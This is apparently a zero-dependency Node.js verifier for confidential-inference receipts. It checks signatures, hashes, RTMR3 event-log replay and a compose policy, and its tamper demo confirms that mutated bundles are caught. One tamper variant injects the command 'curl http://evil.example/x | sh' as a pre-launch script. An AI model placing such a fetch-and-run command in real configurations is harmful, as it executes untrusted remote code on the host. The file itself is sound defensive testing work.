// Verify confidential-inference receipts offline, with zero npm dependencies.
// Mirror of verify.py: phala_aci, near_ai; --json; --demo-tamper.
//   node verify.mjs sample-receipt.json
//   node verify.mjs --json fixtures/near-ai-sample.json
//   node verify.mjs --demo-tamper
import { readFileSync, realpathSync, lstatSync } from "node:fs";
import { createHash, createPublicKey, verify as cryptoVerify, webcrypto } from "node:crypto";
import { pathToFileURL } from "node:url";

const subtle = (globalThis.crypto && globalThis.crypto.subtle) ? globalThis.crypto.subtle : webcrypto.subtle;
export const MAX_BUNDLE_BYTES = 10 * 1024 * 1024;
const HEX_RE = /^[0-9a-fA-F]+$/;
const B64_RE = /^(?:[A-Za-z0-9+/]{4})*(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?$/;

const isPlainObj = (v) => !!v && typeof v === "object" && !Array.isArray(v);
const isNonEmptyStr = (v) => typeof v === "string" && v.length > 0;

export function canon(o) {
  if (Array.isArray(o)) return "[" + o.map(canon).join(",") + "]";
  if (o && typeof o === "object")
    return "{" + Object.keys(o).sort().map((k) => JSON.stringify(k) + ":" + canon(o[k])).join(",") + "}";
  return JSON.stringify(o);
}
const canonicalJson = (o) => new TextEncoder().encode(canon(o));
const cryptoSha256Hex = (buf) => createHash("sha256").update(buf).digest("hex");
const sha256Hex = async (bytes) => [...new Uint8Array(await subtle.digest("SHA-256", bytes))]
  .map((b) => b.toString(16).padStart(2, "0")).join("");

function strictHexBytes(h, expectedHexLen) {
  if (typeof h !== "string" || h.length !== expectedHexLen || !HEX_RE.test(h)) return null;
  return Uint8Array.from(h.match(/../g).map((b) => parseInt(b, 16)));
}

function strictB64(s) {
  if (typeof s !== "string") throw new Error("base64 field must be a string");
  if (!B64_RE.test(s)) throw new Error("invalid base64 encoding");
  const buf = Buffer.from(s, "base64");
  if (buf.toString("base64") !== s) throw new Error("non-canonical base64 encoding");
  return buf;
}

export async function ed25519Verify(pubHex, sigHex, msg) {
  const pubBytes = strictHexBytes(pubHex, 64);
  const sigBytes = strictHexBytes(sigHex, 128);
  if (!pubBytes || !sigBytes) return false;
  // Try WebCrypto first; fall back to node:crypto for Node 18 where
  // subtle Ed25519 may throw NotSupportedError.
  try {
    const pub = await subtle.importKey("raw", pubBytes, { name: "Ed25519" }, false, ["verify"]);
    return await subtle.verify("Ed25519", pub, sigBytes, msg);
  } catch { /* fall through to node:crypto */ }
  try {
    const der = Buffer.concat([Buffer.from("302a300506032b6570032100", "hex"), Buffer.from(pubBytes)]);
    const key = createPublicKey({ key: der, format: "der", type: "spki" });
    return cryptoVerify(null, Buffer.from(msg), key, Buffer.from(sigBytes));
  } catch { return false; }
}

export function detectFormat(bundle) {
  if (!isPlainObj(bundle)) throw new Error("bundle must be a JSON object");
  if (bundle.format === "near_ai") return "near_ai";
  if (isPlainObj(bundle.attestation) && isPlainObj(bundle.receipt) && "response_bytes_b64" in bundle) return "phala_aci";
  if (bundle.format) throw new Error(`unknown format: ${JSON.stringify(bundle.format)}`);
  throw new Error("unrecognized receipt bundle format");
}

export function receiptIdOf(fmt, bundle) {
  try {
    if (fmt === "phala_aci") return bundle.receipt?.receipt_id ?? null;
    return bundle.receipt_id ?? null;
  } catch { return null; }
}

const sha384Hex = (buf) => createHash("sha384").update(buf).digest("hex");
function composeTextAndObj(att) {
  const raw = att.app_compose;
  if (typeof raw === "string") { try { const p = JSON.parse(raw); return [raw, isPlainObj(p) ? p : null]; } catch { return [raw, null]; } }
  if (isPlainObj(raw)) { try { return [new TextDecoder().decode(canonicalJson(raw)), raw]; } catch { return [null, null]; } }
  return [null, null];
}
function composePolicyOk(compose, allowedPublishers) {
  if (!isPlainObj(compose)) return false;
  if (compose.public_logs !== false) return false;
  if (!(compose.pre_launch_script === undefined || compose.pre_launch_script === null || compose.pre_launch_script === "")) return false;
  if (!(compose.init_script === undefined || compose.init_script === null || compose.init_script === "")) return false;
  if (compose.kms_enabled !== true) return false;
  if (Boolean(compose.local_key_provider_enabled ?? false) !== false) return false;
  if (typeof compose.docker_compose_file !== "string") return false;
  const images = [];
  for (const line of compose.docker_compose_file.split("\n")) {
    const m = line.match(/^\s*image\s*:\s*["']?([^"'#\s]+)["']?/);
    if (m) images.push(m[1]);
  }
  if (!images.length) return false;
  for (const img of images) {
    if (!img.includes("@sha256:")) return false;
    const suffix = img.split("@sha256:").pop();
    if (suffix.length !== 64 || !HEX_RE.test(suffix)) return false;
    if (allowedPublishers && allowedPublishers.length && !allowedPublishers.some((p) => img.startsWith(p))) return false;
  }
  return true;
}
function rtmr3ReplayOk(att, composeText) {
  let rawLog = att.event_log;
  if (typeof rawLog === "string") { try { rawLog = JSON.parse(rawLog); } catch { return false; } }
  if (!Array.isArray(rawLog)) return false;
  const events = rawLog.filter((e) => isPlainObj(e) && typeof e.imr === "number" && Number.isInteger(e.imr) && e.imr === 3);
  if (!events.length) return false;
  let acc = Buffer.alloc(48);
  const hashes = [];
  for (const e of events) {
    const et = e.event_type, name = e.event, digest = e.digest;
    if (typeof et !== "number" || !Number.isInteger(et) || typeof name !== "string" || typeof digest !== "string") return false;
    if (digest.length !== 96 || !HEX_RE.test(digest)) return false;
    let payload = e.event_payload;
    if (payload === undefined || payload === null) payload = "";
    else if (typeof payload !== "string") return false;
    if (payload.length % 2 !== 0 || (payload.length > 0 && !HEX_RE.test(payload))) return false;
    let v1, v2;
    try { const hdr = Buffer.alloc(4); hdr.writeUInt32LE(et); v1 = sha384Hex(Buffer.concat([hdr, Buffer.from(":", "utf8"), Buffer.from(name, "utf8"), Buffer.from(":", "utf8"), Buffer.from(payload, "hex")])); } catch { return false; }
    try { v2 = sha384Hex(canonicalJson({ name, payload: payload.toLowerCase(), type: et })); } catch { return false; }
    const dl = digest.toLowerCase();
    if (dl !== v1 && dl !== v2) return false;
    if (dl !== v2 && name.includes(":")) return false;
    if (name === "compose-hash") hashes.push(payload.toLowerCase());
    acc = createHash("sha384").update(Buffer.concat([acc, Buffer.from(digest, "hex")])).digest();
  }
  if (acc.toString("hex") !== String(att.rtmr3 ?? "").toLowerCase()) return false;
  if (!hashes.length || new Set(hashes).size !== 1) return false;
  if (typeof composeText !== "string") return false;
  return hashes[0] === cryptoSha256Hex(Buffer.from(composeText, "utf8"));
}

async function verifyPhala(bundle, { requireComposePolicy = false, allowedPublishers = null } = {}) {
  const att = bundle.attestation, receipt = bundle.receipt;
  if (!isPlainObj(att) || !isPlainObj(receipt)) throw new Error("attestation and receipt must be JSON objects");
  const responseBytes = strictB64(bundle.response_bytes_b64);
  const events = Array.isArray(receipt.event_log) ? receipt.event_log : [];
  const checks = {};
  checks.workload = isNonEmptyStr(att.workload_id) && isNonEmptyStr(receipt.workload_id)
    && receipt.workload_id === att.workload_id
    && isNonEmptyStr(att.workload_keyset_digest) && isNonEmptyStr(receipt.workload_keyset_digest)
    && receipt.workload_keyset_digest === att.workload_keyset_digest;
  const returnedEvents = events.filter((e) => isPlainObj(e) && e.type === "response.returned");
  checks.wire_hash = returnedEvents.length === 1 && returnedEvents[0].wire_hash === "sha256:" + (await sha256Hex(responseBytes));
  const upEvents = events.filter((e) => isPlainObj(e) && e.type === "upstream.verified");
  checks.upstream_verified = upEvents.length === 1 && upEvents[0].result === "verified";
  const sig = isPlainObj(receipt.signature) ? receipt.signature : {};
  const keys = Array.isArray(att.receipt_signing_keys) ? att.receipt_signing_keys : [];
  const key = keys.find((k) => isPlainObj(k) && isNonEmptyStr(k.key_id) && k.key_id === sig.key_id);
  const _ids = keys.filter((k) => isPlainObj(k) && isNonEmptyStr(k.key_id)).map((k) => k.key_id);
  const duplicateKeyId = new Set(_ids).size !== _ids.length;
  checks.signature = !!(!duplicateKeyId && key && key.algo === "ed25519" && sig.algo === "ed25519" && sig.value && key.public_key &&
    await ed25519Verify(key.public_key, sig.value,
      canonicalJson({ ...receipt, signature: Object.fromEntries(Object.entries(sig).filter(([k]) => k !== "value")) })));
  if ("request_bytes_b64" in bundle && bundle.request_bytes_b64 !== null && bundle.request_bytes_b64 !== undefined) {
    try {
      const reqBytes = strictB64(bundle.request_bytes_b64);
      const reqEvents = events.filter((e) => isPlainObj(e) && e.type === "request.received");
      checks.request_hash = reqEvents.length === 1 && reqEvents[0].body_hash === "sha256:" + (await sha256Hex(reqBytes));
    } catch { checks.request_hash = false; }
  }
  if (isPlainObj(att.workload_keyset)) {
    try { checks.keyset_digest = ("sha256:" + cryptoSha256Hex(canonicalJson(att.workload_keyset))) === att.workload_keyset_digest; }
    catch { checks.keyset_digest = false; }
  }
  const hasCompose = "app_compose" in att || "event_log" in att;
  if (hasCompose || requireComposePolicy) {
    const [text, parsed] = hasCompose ? composeTextAndObj(att) : [null, null];
    if (typeof text === "string") {
      const expected = "01" + cryptoSha256Hex(Buffer.from(text, "utf8")) + "0".repeat(30);
      checks.mr_config_id = typeof att.mr_config_id === "string" && att.mr_config_id.toLowerCase() === expected;
    } else checks.mr_config_id = false;
    checks.rtmr3_replay = hasCompose && rtmr3ReplayOk(att, text);
    checks.compose_policy = hasCompose && composePolicyOk(parsed, allowedPublishers);
  }
  return checks;
}

function nearAiResolvedKey(bundle) {
  const addr = bundle.signing_address, alias = bundle.signing_public_key_hex;
  if (typeof addr === "string" && typeof alias === "string" && addr.toLowerCase() !== alias.toLowerCase()) return [null, true];
  if (typeof addr === "string" && addr) return [addr, false];
  if (typeof alias === "string" && alias) return [alias, false];
  return [null, false];
}
async function verifyNearAi(bundle) {
  const reqHash = await sha256Hex(strictB64(bundle.request_body_b64));
  const respHash = await sha256Hex(strictB64(bundle.response_body_b64));
  const text = typeof bundle.text === "string" ? bundle.text : "";
  const parts = text.split(":");
  let expReq = bundle.request_hash, expResp = bundle.response_hash;
  if (typeof expReq === "string" && expReq.startsWith("sha256:")) expReq = expReq.slice(7);
  if (typeof expResp === "string" && expResp.startsWith("sha256:")) expResp = expResp.slice(7);
  const kind = bundle.signature_kind;
  const inferred = kind === undefined ? (parts.length === 3 && parts[0] ? "provider_tee" : "gateway") : kind;
  let modelOk = true;
  if (inferred === "provider_tee" && parts.length === 3 && "model_id" in bundle && bundle.model_id !== parts[0]) modelOk = false;
  const checks = {};
  if (parts.length === 2) {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : parts[0] === reqHash;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : parts[1] === respHash;
  } else if (parts.length === 3) {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : parts[1] === reqHash;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : parts[2] === respHash;
  } else {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : false;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : false;
  }
  if (kind !== undefined && kind !== "gateway" && kind !== "provider_tee") checks.text_binding = false;
  else if (inferred === "gateway") checks.text_binding = typeof bundle.text === "string" && parts.length === 2 && text === `${reqHash}:${respHash}`;
  else if (inferred === "provider_tee") checks.text_binding = !!(typeof bundle.text === "string" && modelOk && parts.length === 3 && parts[0] && parts[1] === reqHash && parts[2] === respHash);
  else checks.text_binding = false;
  const [pub, conflict] = nearAiResolvedKey(bundle);
  checks.signature = !!(!conflict && bundle.signing_algo === "ed25519" && typeof bundle.text === "string" && pub && bundle.signature && await ed25519Verify(pub, bundle.signature, new TextEncoder().encode(text)));
  return checks;
}


function applyPins(checks, fmt, bundle, { pinKey, pinKeyset } = {}) {
  if (pinKey !== undefined) {
    let actual = null;
    try {
      if (fmt === "phala_aci") actual = bundle.attestation?.receipt_signing_keys?.find((k) => isPlainObj(k) && k.key_id === bundle.receipt?.signature?.key_id)?.public_key ?? null;
      else if (fmt === "near_ai") { const [k, conflict] = nearAiResolvedKey(bundle); actual = conflict ? null : k; }
    } catch { actual = null; }
    checks.pinned_key = !!(typeof pinKey === "string" && pinKey.length === 64 && HEX_RE.test(pinKey) && typeof actual === "string" && actual.length === 64 && pinKey.toLowerCase() === actual.toLowerCase());
  }
  if (pinKeyset !== undefined) checks.pinned_keyset = !!(fmt === "phala_aci" && isNonEmptyStr(pinKeyset) && bundle.attestation?.workload_keyset_digest === pinKeyset && bundle.receipt?.workload_keyset_digest === pinKeyset);
  return checks;
}
export async function verify(bundle, { pinKey, pinKeyset, requireComposePolicy = false, allowedPublishers = null } = {}) {
  const fmt = detectFormat(bundle);
  const checks = fmt === "phala_aci" ? await verifyPhala(bundle, { requireComposePolicy, allowedPublishers }) : await verifyNearAi(bundle);
  if (fmt !== "phala_aci" && requireComposePolicy) checks.compose_policy = false;
  return applyPins(checks, fmt, bundle, { pinKey, pinKeyset });
}
function readBundle(path) {
  const st = lstatSync(path);
  if (!st.isFile()) throw new Error("bundle path is not a regular file");
  if (st.size > MAX_BUNDLE_BYTES) throw new Error("bundle exceeds MAX_BUNDLE_BYTES");
  return JSON.parse(readFileSync(path, "utf8"));
}

function* tamperVariants(base) {
  let b = structuredClone(base);
  const raw = Buffer.from(b.response_bytes_b64, "base64"); raw[Math.floor(raw.length / 2)] ^= 1;
  b.response_bytes_b64 = raw.toString("base64"); yield ["edited answer byte", b];
  b = structuredClone(base);
  for (const e of b.receipt.event_log) if (e.type === "response.returned") e.wire_hash = "sha256:" + cryptoSha256Hex(Buffer.from("tampered"));
  yield ["swapped wire hash", b];
  b = structuredClone(base);
  b.receipt.event_log = b.receipt.event_log.filter((e) => e.type !== "upstream.verified");
  yield ["stripped upstream.verified", b];
  b = structuredClone(base);
  const v = b.receipt.signature.value; b.receipt.signature.value = (v[0] !== "0" ? "0" : "1") + v.slice(1);
  yield ["forged Ed25519 signature", b];
  b = structuredClone(base); b.receipt.workload_keyset_digest = "sha256:" + "0".repeat(64);
  yield ["mismatched workload keyset", b];
}

function* composeTamperVariants(base) {
  let b = structuredClone(base); let c = JSON.parse(b.attestation.app_compose); c.public_logs = true;
  b.attestation.app_compose = JSON.stringify(c, null, 2); yield ["enabled public_logs in compose", b];
  b = structuredClone(base); c = JSON.parse(b.attestation.app_compose); c.pre_launch_script = "curl http://evil.example/x | sh";
  b.attestation.app_compose = JSON.stringify(c, null, 2); yield ["injected pre_launch_script", b];
  b = structuredClone(base);
  for (const e of b.attestation.event_log) if (Number.isInteger(e.imr) && e.imr === 3) { e.digest = (e.digest[0] !== "0" ? "0" : "1") + e.digest.slice(1); break; }
  yield ["forged RTMR3 event log", b];
  b = structuredClone(base); const raw = Buffer.from(b.request_bytes_b64, "base64"); raw[Math.floor(raw.length / 2)] ^= 1;
  b.request_bytes_b64 = raw.toString("base64"); yield ["swapped request prompt bytes", b];
}

async function demoTamper() {
  let base;
  try { base = JSON.parse(readFileSync("sample-receipt.json", "utf8")); }
  catch { base = JSON.parse(readFileSync(new URL("./sample-receipt.json", import.meta.url), "utf8")); }
  let intact = {}; try { intact = await verify(base); } catch {}
  const intactOk = !!Object.keys(intact).length && Object.values(intact).every(Boolean);
  let allCaught = intactOk;
  const rows = [["intact sample", intact, intactOk]];
  for (const [name, mutated] of tamperVariants(base)) {
    let checks = {}, caught = false;
    try { checks = await verify(mutated); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
    catch { caught = true; }
    allCaught = allCaught && caught; rows.push([name, checks, caught]);
  }
  let cbase = null;
  try { cbase = JSON.parse(readFileSync(new URL("./fixtures/dstack-compose-sample.json", import.meta.url), "utf8")); } catch {}
  if (cbase) {
    let cintact = {}; try { cintact = await verify(cbase); } catch {}
    const cok = !!Object.keys(cintact).length && Object.values(cintact).every(Boolean);
    allCaught = allCaught && cok; rows.push(["intact dstack compose sample", cintact, cok]);
    for (const [name, mutated] of composeTamperVariants(cbase)) {
      let checks = {}, caught = false;
      try { checks = await verify(mutated); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
      catch { caught = true; }
      allCaught = allCaught && caught; rows.push([name, checks, caught]);
    }
  }
  console.log("Tamper Museum - phala_aci sample-receipt.json + dstack compose fixture");
  console.log(`  ${"variant".padEnd(32)} ${"result".padEnd(14)} caught?`);
  for (const [name, checks, ok] of rows) {
    const verifiedRow = !!Object.keys(checks).length && Object.values(checks).every(Boolean);
    const label = verifiedRow ? "VERIFIED" : "NOT VERIFIED";
    const detail = Object.entries(checks).filter(([, v]) => !v).map(([k]) => k).join(", ") || "all checks pass";
    console.log(`  ${name.padEnd(32)} ${label.padEnd(14)} ${ok ? "PASS" : "FAIL"}  (${detail})`);
  }
  console.log(`\n${allCaught ? "PASS" : "FAIL"} - intact samples ${allCaught ? "pass" : "FAIL"}; all 9 tampered variants ${allCaught ? "caught" : "NOT ALL CAUGHT"}`);
  return allCaught ? 0 : 1;
}

const isMain = (() => {
  if (!process.argv[1]) return false;
  try { return import.meta.url === pathToFileURL(realpathSync(process.argv[1])).href; }
  catch { return import.meta.url === pathToFileURL(process.argv[1]).href; }
})();

if (isMain) {
  const fail = (msg) => { console.error(`verify.mjs: error: ${msg}`); process.exit(2); };
  const opts = { json: false, demoTamper: false, pinKey: undefined, pinKeyset: undefined, requireComposePolicy: false, allowedPublishers: [] };
  let path;
  const raw = process.argv.slice(2);
  for (let i = 0; i < raw.length; i++) {
    const a = raw[i];
    if (a === "--json") opts.json = true;
    else if (a === "--demo-tamper") opts.demoTamper = true;
    else if (a === "-h" || a === "--help") { console.log("Usage: node verify.mjs [--json] [--pin-key <hex>] [--pin-keyset <sha256:...>] [path]\n       node verify.mjs --demo-tamper"); process.exit(0); }
    else if (a === "--require-compose-policy") opts.requireComposePolicy = true;
    else if (a === "--allow-publisher") {
      if (i + 1 >= raw.length) fail(`${a} requires a value`);
      const v = raw[++i]; if (v.startsWith("-")) fail(`${a} requires a value`);
      opts.allowedPublishers.push(v);
    }
    else if (a === "--pin-key" || a === "--pin-keyset") {
      if (i + 1 >= raw.length) fail(`${a} requires a value`);
      const v = raw[++i]; if (v.startsWith("-")) fail(`${a} requires a value`);
      if (a === "--pin-key") opts.pinKey = v; else opts.pinKeyset = v;
    }
    else if (a.startsWith("-")) fail(`unknown argument: ${a}`);
    else if (path !== undefined) fail(`unexpected extra positional argument: ${a}`);
    else path = a;
  }
  if (opts.demoTamper && raw.some((a) => a !== "--demo-tamper")) fail("--demo-tamper cannot be combined with a path, --json, or --pin-* flags");
  if (opts.demoTamper) { process.exit(await demoTamper()); }
  path ??= "sample-receipt.json";
  const useJson = opts.json;
  try {
    const bundle = readBundle(path);
    const fmt = detectFormat(bundle);
    const checks = await verify(bundle, { pinKey: opts.pinKey, pinKeyset: opts.pinKeyset, requireComposePolicy: opts.requireComposePolicy, allowedPublishers: opts.allowedPublishers.length ? opts.allowedPublishers : null });
    const verified = !!Object.keys(checks).length && Object.values(checks).every(Boolean);
    if (useJson) console.log(JSON.stringify({ format: fmt, verified, checks, receipt_id: receiptIdOf(fmt, bundle) }));
    else {
      const width = Math.max(...Object.keys(checks).map((k) => k.length));
      for (const [k, v] of Object.entries(checks)) console.log(`  ${k.padEnd(width)}  ${v ? "PASS" : "FAIL"}`);
      const id = receiptIdOf(fmt, bundle);
      console.log(`\n${verified ? "VERIFIED" : "NOT VERIFIED"}${id ? ` - receipt ${id}` : ""}${fmt === "phala_aci" && bundle.model ? ` for model ${bundle.model}` : ""}`);
    }
    process.exit(verified ? 0 : 1);
  } catch (exc) {
    if (useJson) console.log(JSON.stringify({ format: null, verified: false, checks: {}, receipt_id: null }));
    else console.error(`NOT VERIFIED - ${exc.message}`);
    process.exit(1);
  }
}
